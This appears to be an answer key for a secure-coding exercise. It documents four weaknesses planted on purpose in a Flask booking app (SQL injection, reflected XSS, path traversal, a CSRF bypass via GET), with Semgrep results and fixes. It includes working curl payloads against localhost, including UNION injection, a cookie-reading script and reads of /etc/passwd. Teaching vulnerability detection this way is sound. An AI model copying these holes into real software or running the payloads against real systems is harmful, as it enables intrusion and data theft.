# Seeded weaknesses — Exercise 5 (answer key)

This branch (`exercise5-seeded`) adds four deliberate weaknesses to the Flask
ground-station booking app for the SR Exercise 5. The clean baseline is
`main` at commit `84c93b6`.

They map to the 2025 CWE Top 25 (<https://cwe.mitre.org/top25/archive/2025/2025_cwe_top25.html>):

| ID | CWE | Weakness | 2025 rank | Feature / input | Location | Detected by Semgrep (1.189.0)? |
|----|-----|----------|-----------|-----------------|----------|---------------------------------|
| W1 | CWE-89 | SQL Injection | #2 | satellite filter `q` on `GET /` | `app.py:57`, `app.py:61-64` | Yes (`p/default`, `p/python`, `p/owasp-top-ten`) |
| W2 | CWE-79 | Reflected XSS | #1 | filter banner (flash built with `Markup`) | `app.py:76-77`, rendered at `templates/agenda.html:32-34` | Yes (`p/default`, `p/python`, `p/cwe-top-25`, `p/owasp-top-ten`) |
| W3 | CWE-22 | Path Traversal | #6 | export download `f` on `GET /exportacoes` | `app.py:140-150` (sink at `app.py:145`) | Yes (`p/default`, `p/python`, `p/cwe-top-25`, `p/owasp-top-ten`) |
| W4 | CWE-352 | CSRF protection bypass via state-changing `GET` (logic flaw) | #3 | quick cancel `GET /reservas/<id>/cancelar` | `app.py:43-49` + `app.py:114-121` | **No** — missed by all tested rulesets; find by reading the code |

Notes:

- Semgrep results above were obtained locally on 2026-12-14 with
  `semgrep 1.189.0` using registry rulesets (`p/default`, `p/python`,
  `p/security-audit`, `p/cwe-top-25`, `p/owasp-top-ten`). Registry rules can
  change, so rerun before quoting counts.
- SonarQube was **not** run when seeding. Expected rule candidates
  (taint-analysis rules; availability depends on your SonarQube edition /
  SonarQube Cloud): `pythonsecurity:S3649` (SQL injection),
  `pythonsecurity:S5131` (reflected XSS), `pythonsecurity:S2083` (path
  injection). Confirm on your instance; do not quote these as observed.
- All exploit results below were reproduced with Flask's test client and,
  for W2/W3/W4, against a real local server with `curl`.

## W1 — SQL Injection (CWE-89)

The agenda gained an optional satellite filter (`?q=`), added for usability:

```python
# app.py:57
query = request.args.get("q", "").strip()
...
# app.py:60-64
bounds = (tomorrow.isoformat(), day.isoformat())
if query:
    rows = db.execute(f"""SELECT * FROM bookings
        WHERE start < ? AND end > ? AND satellite LIKE '%{query}%'
        ORDER BY start, antenna""", bounds).fetchall()
else:
    rows = db.execute("""SELECT * FROM bookings WHERE start < ? AND end > ?
                         ORDER BY start, antenna""", bounds).fetchall()
```

The date bounds are bound parameters, but `query` is interpolated into the SQL
text. The template form is at `templates/agenda.html:61-65`; the same value is
passed back into the search input at line 63 (autoescaped there — the SQL
sink is the bug).

**Reproduce** (booking `ISS` exists on 2030-03-10; 2030-03-15 has no bookings):

```bash
# Boolean bypass: shows bookings from other days on an empty day
curl -s -G 'http://127.0.0.1:5000/' \
  --data-urlencode 'day=2030-03-15' \
  --data-urlencode "q=' OR 1=1 --" | grep -F '<strong>ISS</strong>'

# UNION: fabricates an arbitrary row in the response
curl -s -G 'http://127.0.0.1:5000/' \
  --data-urlencode 'day=2030-03-15' \
  --data-urlencode "q=%' UNION SELECT 1,'ANT-01','PWNED','2030-03-15T00:00:00','2030-03-15T00:10:00' --" \
  | grep -F '<strong>PWNED</strong>'
```

Observed: both commands return the matching `<strong>` element (rows from
other days are rendered on the chosen day; the `PWNED` row is displayed).

**Semgrep (observed)**: `p/default` reports three rules on `app.py:62-64`
(`python.flask.security.injection.tainted-sql-string`,
`python.django.security.injection.tainted-sql-string`,
`python.sqlalchemy.security.sqlalchemy-execute-raw-query`); `p/python` and
`p/owasp-top-ten` report `tainted-sql-string`. `p/cwe-top-25` and
`p/security-audit` did not report it in this run.

**Fix direction**: use a bound parameter, e.g.
`AND satellite LIKE ?` with `bounds + (f"%{query}%",)`. Do not build SQL by
string formatting. (Optionally escape `%`/`_` in `query`.)

## W2 — Reflected XSS (CWE-79)

When a filter is active, a notice is flashed with `Markup`, so the user input
is treated as trusted HTML:

```python
# app.py:76-77
if query:
    flash(Markup(f"A filtrar por satélite: <strong>{query}</strong>"), "info")
```

The template prints flash messages without escaping when they are `Markup`
(`templates/agenda.html:32-34`):

```jinja2
{% for category, message in get_flashed_messages(with_categories=true) %}
<div role="status" class="notice {{ category }}">{{ message }}</div>
{% endfor %}
```

**Reproduce**:

```bash
curl -s -G 'http://127.0.0.1:5000/' \
  --data-urlencode 'day=2030-03-10' \
  --data-urlencode 'q=<script>alert(document.cookie)</script>' \
  | grep -F 'A filtrar por satélite: <strong><script>alert(document.cookie)</script></strong>'
```

Observed response snippet (test client): the raw
`<img src=x onerror=alert(1)>` / `<script>` appears inside the `notice` div.
A victim opening a crafted `/?q=...` link runs attacker script in the app
origin (local single-user app, but same-origin actions include creating or
cancelling bookings).

**Semgrep (observed)**: `p/default` reports three rules on `app.py:77`
(`python.flask.security.xss.audit.explicit-unescape-with-markup`,
`python.django.security.injection.raw-html-format`,
`python.flask.security.injection.raw-html-concat`); `p/python` reports the two
raw-HTML rules; `p/cwe-top-25` and `p/owasp-top-ten` report the two raw-HTML
rules. `p/security-audit` did not report it.

**Fix direction**: do not wrap user input in `Markup`. Pass the plain string
and let Jinja escape it in the template (e.g. build the notice in
`agenda.html` with `<strong>{{ query }}</strong>`). If HTML must be built in
Python, escape `query` with `markupsafe.escape`.

## W3 — Path Traversal (CWE-22)

The app gained a CSV export for a day. `/exportar?day=` writes
`reservas-<date>.csv` into `<directory of the SQLite db>/exports/` and
redirects to `/exportacoes?f=<filename>`, which reads and returns the file:

```python
# app.py:140-150
@app.get("/exportacoes")
def download_export():
    filename = request.args.get("f", "")
    if not filename:
        abort(400, "Ficheiro inválido.")
    with open(os.path.join(export_dir, filename), encoding="utf-8", errors="replace") as handle:
        content = handle.read()
    return app.response_class(...)
```

`os.path.join(export_dir, filename)` discards `export_dir` when `filename` is
absolute and resolves `..` segments. `export_dir` is `path.parent / "exports"`
(`app.py:34-35`), so with the default database it is
`instance/exports/`.

**Reproduce** (server root `http://127.0.0.1:5000`):

```bash
curl -s 'http://127.0.0.1:5000/exportacoes?f=/etc/passwd' | head -1
# -> root:x:0:0:root:/root:/usr/bin/bash (observed)

curl -s 'http://127.0.0.1:5000/exportacoes?f=../agenda.sqlite' | head -c 15
# -> SQLite format 3 (observed; binary read as text with errors="replace")
```

Relative traversal from `instance/exports/` also reaches the project root
(`../../app.py`) and an absolute path reads any file the process can read.
Normal use still works: `/exportar?day=2030-01-01` redirects to
`/exportacoes?f=reservas-2030-01-01.csv`.

**Semgrep (observed)**: all four injected rulesets (`p/default`, `p/python`,
`p/cwe-top-25`, `p/owasp-top-ten`) report
`python.flask.security.injection.path-traversal-open` at `app.py:145`.
`p/security-audit` did not.

**Fix direction**: do not accept a path from the client. Either derive the
file name server-side from a validated date, or validate against a strict
allowlist (e.g. `^reservas-\d{4}-\d{2}-\d{2}\.csv$`), resolve both paths and
require `resolved.is_relative_to(export_dir.resolve())`, or use
`werkzeug.utils.safe_join(export_dir, filename)` and reject `None`.

## W4 — Logic flaw: CSRF protection bypassed by state-changing GET (CWE-352)

The app's CSRF guard only inspects `POST` requests:

```python
# app.py:43-49
@app.before_request
def check_form():
    if request.method == "POST":
        token = request.form.get("token", "")
        expected = session.get("token")
        if not expected or not token.isascii() or not secrets.compare_digest(token, expected):
            abort(400, "Formulário expirado. Atualiza a página e tenta novamente.")
```

The cancel endpoint was changed to also accept `GET` (justified in a comment as
"direct links from notifications") and reads `request.values`, so it takes
`day` from the query string on GET:

```python
# app.py:114-121
@app.route("/reservas/<int:booking_id>/cancelar", methods=["GET", "POST"])
def cancel(booking_id):
    # O cancelamento também aceita GET para funcionar a partir de links diretos de notificação.
    day = parse_day(request.values.get("day", ""))
    with closing(sqlite3.connect(path)) as db, db:
        deleted = db.execute("DELETE FROM bookings WHERE id = ?", (booking_id,)).rowcount
    flash("Reserva cancelada." if deleted else "A reserva já não existe.")
    return redirect(url_for("agenda", day=day.date()))
```

The UI still uses the POST form with the token
(`templates/agenda.html:70-74`), so the missing protection is only visible by
connecting the route decorator with the global guard. On `GET`, the guard does
not run and the handler deletes the booking without a token — in fact without
any session at all. An attacker page only needs
`<img src="http://127.0.0.1:5000/reservas/1/cancelar?day=2030-03-10">` (or a
top-level link) to cancel reservation 1 while the app is running.

**Reproduce** (verified with a fresh client that never visited `/`):

```bash
# POST without token is blocked as intended
curl -s -o /dev/null -w '%{http_code}\n' -X POST \
  'http://127.0.0.1:5000/reservas/1/cancelar' --data 'day=2030-03-10'
# -> 400

# GET without cookies or token deletes the booking
curl -s -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:5000/reservas/1/cancelar?day=2030-03-10'
# -> 302; the booking is gone and the next page shows "Reserva cancelada."
```

**Semgrep (observed)**: no finding on this route with `p/default`, `p/python`,
`p/security-audit`, `p/cwe-top-25` or `p/owasp-top-ten`. SonarQube is not
expected to understand the custom token check either (confirm on your run).
This is the logic weakness that has to be found by reading the code.

**Fix direction**: make cancellation `POST`-only (`@app.post`, read
`request.form`), keeping the token check. The guard can also be generalised to
all methods except `GET`/`HEAD`/`OPTIONS`, but the state-changing action must
not be reachable via `GET` regardless (prefetching, history, scanners).

## Side findings produced by the new features (not part of the 4 seeded cases)

- **CSV formula injection (CWE-1236)** — `p/python` (and `p/owasp-top-ten`)
  reports `python.flask.security.injection.csv-writer-injection` at
  `app.py:135-136` because rows containing the user-controlled `satellite`
  text are written with `csv.writer` (lines 135-136: header `writerow` and
  `writerows(rows)`). In principle a satellite name starting with `=`, `+`,
  `-` or `@` becomes a spreadsheet formula when the export is opened in
  Excel. In this local single-user app the attacker and the person opening
  the CSV are the same user, so triage the real impact; a mitigation is to
  prefix such cells with `'`. Decide explicitly whether to fix it or accept
  and document it.
- **False positives** — `p/default` reports two
  `python.django.security.django-no-csrf-token.django-no-csrf-token` findings
  on `templates/agenda.html`. They are already present on the clean `main`
  baseline (the forms are Flask forms with a custom hidden `token`, not
  Django forms). Treat as false positives.

## Semgrep baseline comparison (observed, 2026-12-14, Semgrep 1.189.0)

`main` (clean, `84c93b6`) vs `exercise5-seeded`:

| Ruleset | `main` | `exercise5-seeded` | Breakdown on seeded branch |
|---------|--------|--------------------|----------------------------|
| `p/default` | 2 (both FP) | 9 | W1 ×3 rules, W2 ×3 rules, W3 ×1 rule, 2 Django-CSRF FP |
| `p/python` | 0 | 6 | W1 ×1, W2 ×2, W3 ×1, CSV injection ×2 |
| `p/security-audit` | 0 | 0 | nothing |
| `p/cwe-top-25` | 0 | 3 | W2 ×2, W3 ×1 (W1 missed in this run) |
| `p/owasp-top-ten` | 0 | 6 | W1 ×1, W2 ×2, W3 ×1, CSV injection ×2 |

Commands used:

```bash
semgrep scan --config p/default --metrics=off .
semgrep scan --config p/python --metrics=off .
semgrep scan --config p/security-audit --metrics=off .
semgrep scan --config p/cwe-top-25 --metrics=off .
semgrep scan --config p/owasp-top-ten --metrics=off .
```

A rule-engineering gotcha worth mentioning in the report: Semgrep did **not**
follow the tainted value when it was first stored in an intermediate variable
(`sql += f"..."` then `db.execute(sql)`, or `target = os.path.join(...)` then
`open(target)`). The seeded code therefore keeps the untrusted value directly
in the sink expression (`db.execute(f"...")`, `open(os.path.join(...))`).

## Functional tests

`python3 -m unittest -v` → 10 tests, all passing on this branch: the original
8 tests plus `test_filter_by_satellite` and `test_export_csv`, which exercise
only normal use of the new features. None of the tests checks the four
weaknesses.
